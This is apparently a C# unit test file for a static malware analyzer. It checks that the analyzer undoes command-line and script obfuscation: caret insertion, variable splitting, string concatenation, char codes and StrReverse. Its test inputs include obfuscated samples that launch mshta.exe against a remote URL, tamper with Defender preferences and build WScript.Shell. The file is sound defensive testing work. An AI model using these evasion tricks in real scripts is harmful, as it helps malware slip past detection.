using System.Diagnostics;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Scripts that break up words so that a filter does not find them.</summary>
public sealed class ScriptTextTests
{
    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    [Theory]
    [InlineData("m^sh^ta.e^xe a", "mshta.exe a")]
    [InlineData("set a=msh\nset b=ta\n%a%%b% x", "mshta x")]
    [InlineData("set \"a=msh ta\"\necho %a%", "echo msh ta")]
    [InlineData("SET x=abcdefgh\necho %X:~1,3% %x:~-2% %x:~2,-3% %x:cd=-%", "echo bcd gh cde ab-efgh")]
    [InlineData("set a=1\n(set b=%a%2)\necho !b!", "echo 12)")]
    [InlineData("%ComSpec:~-7,3% /c x", "cmd /c x")]
    [InlineData("msh^\r\nta x", "mshta x")]
    [InlineData("set a=%a%%a%\necho %unknown% [%a:~9999,1%]", "echo %unknown% []")]
    public void CommandLine_IsPutTogether(string script, string lastLine) =>
        Assert.Equal(lastLine, ScriptText.Plain(script, isBatch: true, isPowerShell: false).Split('\n')[^1]);

    [Theory]
    [InlineData("&('i'+'e'+\"x\") a", "&('iex\") a")]
    [InlineData("n`ew-ob`ject", "new-object")]
    [InlineData("[char]105+[char]0x65 + ([char]120)", "\"iex\"")]
    [InlineData("\"{1}{0}{2}\" -f 'b', 'a', 'c'", "\"abc\"")]
    [InlineData("Chr(83) & Chr(&H65) & ChrW(116)", "\"Set\"")]
    [InlineData("StrReverse(\"llehs\")", "\"shell\"")]
    [InlineData("a = \"Scr\" & _\r\n \"ipt\"", "a = \"Script\"")]
    public void Texts_AreJoined(string script, string expected) => Assert.Equal(expected, ScriptText.Plain(script, isBatch: false, isPowerShell: true));

    [Fact]
    public void ScriptWithoutTricks_StaysAsItIs()
    {
        Assert.Empty(ScriptText.Plain("Get-ChildItem | Sort-Object Name", isBatch: false, isPowerShell: true));
        Assert.Empty(ScriptText.Plain("@echo off\r\ncopy a.txt b.txt\r\n", isBatch: true, isPowerShell: false));
    }

    [Theory]
    [InlineData("a.cmd", "@echo off\r\nset a=msh\r\nset b=ta.exe\r\nstart %a%%b% https://files.sign-in.cfd/a", "NL-YARA-002")]
    [InlineData("a.ps1", "Set-M`pPref`erence -a b", "NL-YARA-011")]
    [InlineData("a.vbs", "Set s = CreateObject(StrReverse(\"llehS.tpircSW\"))", "NL-YARA-003")]
    [InlineData("a.js", "var s = new ActiveXObject('WScr' + 'ipt.Sh' + 'ell')", "NL-YARA-003")]
    public void BrokenWords_AreFoundAndSuspicious(string name, string script, string rule)
    {
        var result = Analyzer.Analyze(name, Encoding.ASCII.GetBytes(script));

        Assert.Contains(result.MatchedRules, r => r.RuleId == rule);
        Assert.Contains(result.Findings, f => f.StartsWith("The script breaks up words", StringComparison.Ordinal));
        Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
    }

    [Fact]
    public void AddressInPieces_IsAnIndicator()
    {
        var result = Analyzer.Analyze("a.bat", "@echo off\r\nset h=files.sign\r\nset t=-in.cfd\r\nstart https://%h%%t%/a.php\r\n"u8.ToArray());

        Assert.Contains(result.CarvedIocs, i => i.Value == "https://files.sign-in.cfd/a.php");
    }

    [Theory]
    [InlineData("a.bat", "@echo off\r\nsetlocal\r\nset JAVA=%ProgramFiles%\\Java\r\nif not exist \"%JAVA%\" exit /b 1\r\n\"%JAVA%\\bin\\java\" -jar app.jar %*\r\n")]
    [InlineData("a.ps1", "$name = \"Hello \" + $env:USERNAME + \"!\"\r\nWrite-Host (\"{0} files\" -f 3)\r\n")]
    [InlineData("a.js", "const greeting = \"Hello \" + \"world\"; console.log(greeting + `line`);")]
    public void OrdinaryScripts_AreBenign(string name, string script) => Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze(name, Encoding.ASCII.GetBytes(script)).Verdict);

    [Theory]
    [InlineData("%a%", 1_000_000)]
    [InlineData("\nset a=%a%%a%%a%x", 100_000)]
    [InlineData("\"+", 1_000_000)]
    [InlineData("\" ", 1_000_000)]
    [InlineData("\"{0}", 500_000)]
    [InlineData("\"{0}\" -f 'a' ", 200_000)]
    [InlineData("chr(1", 500_000)]
    [InlineData("&set ", 500_000)]
    [InlineData("%a:~", 500_000)]
    public void HostileScripts_TakeLittleTime(string part, int count)
    {
        var script = "set a=1234567890\n" + string.Concat(Enumerable.Repeat(part, count));
        var clock = Stopwatch.StartNew();

        Assert.InRange(ScriptText.Plain(script, isBatch: true, isPowerShell: false).Length, 0, script.Length + 5_000_000);
        ScriptText.Plain(script, isBatch: false, isPowerShell: true);

        Assert.True(clock.Elapsed < TimeSpan.FromSeconds(5), $"took {clock.Elapsed}");
    }
}
